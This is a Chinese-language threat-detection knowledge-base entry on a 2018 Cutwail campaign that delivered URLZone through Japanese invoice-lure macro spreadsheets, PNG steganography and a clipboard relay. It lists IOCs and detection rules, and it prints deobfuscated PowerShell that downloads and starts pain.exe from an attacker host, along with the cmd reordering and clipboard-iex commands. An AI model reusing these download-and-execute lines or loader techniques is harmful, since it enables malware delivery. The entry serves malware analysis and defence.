---
id: defense-detection-cutwail-urlzone-stego-campaign-ioc
title: Cutwail 日文垃圾邮件用隐写术传播 URLZone 的活动检测：宏 Excel DOC2410201810{DIGIT[6]}.xls → cmd /V:ON 字符重排 → imgbox PNG 蓝绿低 4 位还原脚本经剪贴板 iex → Get-Culture 匹配 ja → pigertime.com/mksettting 下载 %TEMP%\pain.exe（URLZone，C2 oaril.com/auth/）的 IOC 与行为
type: scenario
domain: defense
path: defense/detection
technique: cutwail-urlzone-stego-campaign-detection-ioc
tags:
- windows
- malware
- ioc
- detection
- cutwail
- urlzone
- steganography
- excel-macro
- powershell
- clipboard
- geofence
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:41:28+08:00'
  notes: 已对照原文与图01-05核对：图01 邮件主题/正文日文模板、图02 2018-10-25 御見積書 78,681 円(消費税込)与『編集を有効にする/コンテンツの有効化』引导、图03 打印机+安卓机器人图、图04 B/G 各 4 bit 示意、图05 移除红信道后前三行隐写区均一致；xls SHA256 54303e5a…、PNG SHA256 73da1112…、URLZone SHA256 03fe36e3…、imgbox/pigertime/oaril 域名与 RSA 公钥逐字一致；DOC2410201810{DIGIT[6]}.xls、cmd /V:ON 下标重排、-band 15 解码、剪贴板中转、Get-Culture『ja』门控、Gozi ISFB 与背景时间线均与原文一致；未执行样本。
url: /docs/defense/detection/defense-detection-cutwail-urlzone-stego-campaign-ioc/
draft: false
kb_aliases:
- Cutwail 隐写活动
- URLZone 隐写投递
- NARWHAL SPIDER Cutwail
- DOC2410201810 Excel 宏
- pigertime.com mksettting
- oaril.com auth URLZone C2
- imgbox A2ZSlW6S_o.png
- 日文发票钓鱼邮件
---

## 一句话结论

Cutwail 垃圾邮件活动（NARWHAL SPIDER，2018-10 日语发票钓鱼）投递启用宏的 Excel `DOC2410201810{DIGIT[6]}.xls`：VBA 起 `cmd.exe /V:ON/C` 用延迟展开 `!lW:~%9,1!` 按下标表逐字符重排还原 stage 2 → 混淆 PowerShell 用 `System.Drawing.Bitmap`+`GetPixel` 取 `images2.imgbox.com` 上 PNG 前 3 行 620 像素的蓝/绿信道低 4 位还原 stage 3 文本并经 `Clip.exe` 送到剪贴板 → 新隐藏 `powershell -STA` 用 `Clipboard::GetText()` + `iex` 执行后 `Clipboard::Clear()` → stage 3 用 `Get-Culture` 匹配 `ja`（日本区域）后从 `pigertime[.]com/mksettting` 下载 `%TEMP%\pain.exe`（URLZone 变种，C2 `https://oaril[.]com/auth/`，附 RSA 公钥）。

## 原理

- **投递与诱饵**：日文垃圾邮件，正文/主题为发票、订单、请款类模板（主题如「注文書の件」「立替金報告書の件です」「申請書類の提出」「請求データ送付します」「納品書フォーマットの送付」；正文如「いつもお世話になります」「追加発注書です。送付致します。」「ご確認のほど、宜しくお願い」）。附件为启用宏的 Excel，文件名 `DOC2410201810{DIGIT[6]}.xls`（前缀 `DOC2410201810` + 6 位数字），SHA256 `54303e5aa05db2becbef0978baa60775858899b17a5d372365ba3c5b1220fd2e`。表格内是 2018-10-25「御見積書」（見積金額 78,681 円 消費税込）模板，页首文字引导受害者：(1) 先在消息栏点「編集を有効にする」(2) 再点「コンテンツの有効化」按钮启用宏。
- **Stage 1（VBA → cmd 延迟展开重排）**：VBA 运行 `cmd.exe /V:ON/C"set lW=<长随机字符池>&&for %9 in (15,2,70,82,45,...,84) do set Rc=!Rc!!lW:~%9,1!&&if %9 geq 84 cmd /C!Rc:~-1334!"`——用延迟展开按 `for %9 in (...)` 下标表从字符池 `lW` 逐字符取出并拼成 `Rc`，`%9 geq 84` 时 `cmd /C !Rc:~-1334!` 执行拼出的 stage 2。静态看宏源码/原始命令行没有完整命令。
- **Stage 2（混淆 PowerShell 下载 PNG、解码、剪贴板中转）**：stage 2 是混淆的 PS 一行：用 `-f` 格式化拼 `sal a New-Object`、`Add-Type -AssemblyName System.Drawing`、`System.Drawing.Bitmap`、`Net.WebClient` 等词；`New-Object Net.WebClient).OpenRead('https://images2.imgbox[.]com/ca/88/A2ZSlW6S_o.png')` 取流给 Bitmap；`0..2` × `0..619` 循环 `GetPixel` 取 `($p.B -band 15)*16 -bor ($p.G -band 15)` 拼出 1860 字节（`$O[0..1341]` 生效），`[System.Text.Encoding]::ASCII.GetString($O[0..1341])` 得到 stage 3 脚本文本；该字符串经管道送入 `c:\windows\system32\Clip.exe`（写剪贴板）。随后 `cmd.exe /c powershell -ExecutionPolicy Bypass -NonInteractive -WindowStyle Hidden -NoProfile -STA -NoLogo -Command "..."`（`-st` 即 `-STA`）：`Add-Type -AssemblyName System.Windows.Forms; iex (Clipboard::GetText()); Clipboard::Clear()`——新 `powershell.exe` 读剪贴板文本并 `iex`，执行后清空剪贴板（stage 3 文本始终不在任何命令行中出现）。
- **PNG**：SHA256 `73da11127aa1da5538d153ba7f063c74fb90af46da581f098f179e1bb8371904`；画面为“打印机+安卓机器人”库存图，隐写数据藏在蓝绿信道低 4 位（B 高半字节、G 低半字节，每像素 1 字节），只在图像前 3 行（3×620=1860 字节）可见（移除红信道可看出前三行统计不同）。
- **Stage 3（日语区域门控 → 下载执行 URLZone）**：反混淆后 PS：
  `$Ds = Get-Culture | Format-List -Property * | Out-String -Stream; if ($Ds -Match "ja") { $urls = "http://pigertime[.]com/mksettting",""; foreach ($url in $urls) { Try { ... $fp = "$env:temp\pain.exe"; $wc = New-Object System.Net.WebClient; $wc.Headers.Add("user-agent","Mozilla/5.0 (Windows NT; Windows NT 10.0; us-US) AppleWebKit/534.6 (KHTML, like Gecko) Chrome/7.0.500.0 Safari/534.6"); $wc.DownloadFile($url, $fp); Start-Process $fp; break } Catch { Write-Host $_.Exception.Message } } }`
  即 `Get-Culture` 输出匹配 `ja`（日文区域）才下载；URL 列表第二个为空串（失败即走空串异常）；下载到 `%TEMP%\pain.exe` 并 `Start-Process`。
- **URLZone**：eCrime 恶意下载器变种，SHA256 `03fe36e396a2730fa9a51c455d39f2ba8168e5e7b1111102c1e349b6eac93778`；C2 `https://oaril[.]com/auth/`；样本内嵌 RSA 公钥（见 PoC）；URLZone 安装成功后 C2 会下发请求再下载执行恶意 payload，此前的垃圾邮件活动下载过 Gozi ISFB。
- **背景**：CrowdStrike 2018-10-24 发现；Cutwail 过去 3 个月相对不活跃，引入隐写术说明 NARWHAL SPIDER 在开发新方法绕过检测；Lurk Downloader 和 StegoLoader 也曾用隐写术。

## 触发条件

- 目标为 Windows + Office，用户打开日文发票/订单诱饵 Excel 并依次点「編集を有効にする」「コンテンツの有効化」启用宏；
- 机器区域设置匹配日文（`Get-Culture` 输出含 `ja`）才会发生 stage 3 下载（非日语环境只见前面阶段，沙箱易漏）；
- 能出网访问 imgbox 与 `pigertime[.]com`（或后续替换的域名），且 `%TEMP%` 可写、`Clip.exe`/`powershell.exe` 可执行。

## 利用步骤

（攻击链速查）

1. 日文垃圾邮件投递 `DOC2410201810{DIGIT[6]}.xls` 宏文档 → 用户启用宏。
2. VBA `cmd.exe /V:ON/C` 延迟展开 `!lW:~%9,1!` 下标重排拼出 stage 2 → `cmd /C !Rc:~-1334!`。
3. 混淆 PS：`Net.WebClient.OpenRead("https://images2.imgbox[.]com/ca/88/A2ZSlW6S_o.png")` → `System.Drawing.Bitmap` + `GetPixel` 低 4 位（B/G）解码 → `ASCII.GetString($O[0..1341])` → `| Clip.exe`。
4. `cmd.exe /c powershell ... -STA -NoLogo -Command "Add-Type -AssemblyName System.Windows.Forms; iex(Clipboard::GetText()); Clipboard::Clear()"`：从剪贴板取 stage 3 并执行、清空。
5. stage 3：`Get-Culture` 含 `ja` → `WebClient.DownloadFile("http://pigertime[.]com/mksettting", "$env:temp\pain.exe")` → `Start-Process`。
6. URLZone 连接 `https://oaril[.]com/auth/`，随后从 C2 下载下一段 payload（此前为 Gozi ISFB）。

## PoC

```text
# 附件 / 投递
文件名: DOC2410201810{DIGIT[6]}.xls（DOC2410201810 + 6 位数字）
XLS SHA256: 54303e5aa05db2becbef0978baa60775858899b17a5d372365ba3c5b1220fd2e
邮件主题: 注文書の件 / 立替金報告書の件です / 申請書類の提出 / 請求データ送付します / 納品書フォーマットの送付

# Stage 1（cmd /V:ON 延迟展开字符重排；节选）
cmd.exe /V:ON/C"set lW=<字符池>&&for %9 in (15,2,70,82,...,84) do set Rc=!Rc!!lW:~%9,1!&&if %9 geq 84 cmd /C!Rc:~-1334!"

# Stage 2 URL 与图像
https://images2.imgbox[.]com/ca/88/A2ZSlW6S_o.png
PNG SHA256: 73da11127aa1da5538d153ba7f063c74fb90af46da581f098f179e1bb8371904
# 解码公式: byte = ((pixel.B -band 15) * 16) -bor (pixel.G -band 15)；前 3 行 620 像素；取 [0..1341]
$48X7::"ascii"."getString"($O[0..1341]) | c:\windows\system32\Clip.exe
cmd.exe /c powershell -ExecutionPolicy Bypass -NonInteractive -WindowStyle Hidden -NoProfile -STA -NoLogo -Command "... Add-Type -AssemblyName System.Windows.Forms; ... Clipboard::GetText() ...; ... Clipboard::Clear() ..."

# Stage 3
http[:]//pigertime[.]com/mksettting
落盘: %TEMP%\pain.exe（原文 $env:temp\pain.exe）
UA: Mozilla/5.0 (Windows NT; Windows NT 10.0; us-US) AppleWebKit/534.6 (KHTML, like Gecko) Chrome/7.0.500.0 Safari/534.6
区域门控: Get-Culture 输出 -Match "ja"

# URLZone
URLZone 样本 SHA256: 03fe36e396a2730fa9a51c455d39f2ba8168e5e7b1111102c1e349b6eac93778
C2: https://oaril[.]com/auth/
RSA 公钥:
-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCmk6zOuYcUd1H6vUyvuxrcozqW
mOl5jTa9HDodiKaPtRPmNv2rRPF/4urX476F+SM6kmLcG04lnE3bEAQzO+kJJx8x
gmxESN8piJ3aSxnjAqpt3rVjmwXmoULE1wnOFCKt32UmfZ7xNaPeYJyLvgcfGMme
MGuPDjhqw5LmxzzSjwIDAQAB
-----END PUBLIC KEY-----
```

## 变体与关联

- 同活动 PNG 隐写加载器手法：[[pentest-initial-access-invoke-psimage-image-host-png-stego-powershell]]（imgbox + GetPixel 低 4 位 + iex；同链路）。
- 同活动 cmd 延迟展开字符重排：[[pentest-initial-access-vba-shell-cmd-delayed-expansion-multistage-powershell]]（`!var:~%o,1!` 累积 → 阈值触发）。
- 同活动剪贴板中转执行：[[pentest-initial-access-powershell-clipboard-relay-clipexe-gettext-iex-clear]]。
- Get-Culture 地区围栏：[[pentest-initial-access-vba-macro-countrysetting-geofence]]（同类 `Get-Culture | Format-List -Property *` 二次校验后 DownloadFile→Start-Process）。
- PowerShell `-f` 拆分拼接与 COMSPEC 下标拼 iex：[[code-analysis-reverse-obfuscation-powershell-envsubstr-index-reorder-deflate-reverse]]、[[code-analysis-reverse-obfuscation-powershell-string-format-concat-backtick-regex-deobfuscation]]。
- 变体：样本不定期更新 imgbox 图床路径、C2 域名与 URL 列表（stage 3 `$urls` 数组可含多个）；URLZone 亦可换 Gozi ISFB 等 payload。

## 检测与防御

- 进程链：`EXCEL.EXE` → `cmd.exe /V:ON`（命令行含 `set ...&&for %9 in (`、`!...:~%9,1!`、`if %9 geq ... cmd /C!...:~-1334!`）→ 混淆 `powershell`（`-ExecutionPolicy Bypass -NonInteractive -WindowStyle Hidden -NoProfile -STA -NoLogo`）→ `c:\windows\system32\Clip.exe` → `powershell`（`System.Windows.Forms` + `Clipboard::GetText`）→ `%TEMP%\pain.exe`。
- PowerShell ScriptBlock/命令行日志：`System.Drawing.Bitmap`+`GetPixel`+`-band 15`、`Net.WebClient`+`OpenRead`、`ASCII.GetString(...) | Clip.exe`、`Clipboard::GetText`、`iex`、`Get-Culture`+`-match "ja"`、`DownloadFile` 到 `%TEMP%`、`Start-Process`。
- 网络：告警 `images2.imgbox.com` 的 PNG 下载（尤其来自 powershell.exe）、`pigertime[.]com/mksettting`、`oaril[.]com/auth/`；DNS/代理日志查 URLZone C2 与对应哈希。
- 文件：查 `DOC2410201810??????.xls` 命名附件；%TEMP% 下 `pain.exe`；用哈希表匹配附件 PNG 与 URLZone 样本。
- 防御：Office 阻止 Internet 宏/受保护视图、ASR 阻止 Office 子进程；启用 PowerShell ScriptBlock 日志、AMSI、约束语言模式；应用白名单禁 `Clip.exe` 由 Office/PS 拉起；邮件网关按以上日文模板与附件名拦截。
- 假阴性：非日文区域不触发 stage 3；离线沙箱抓不到 imgbox 也会中断。
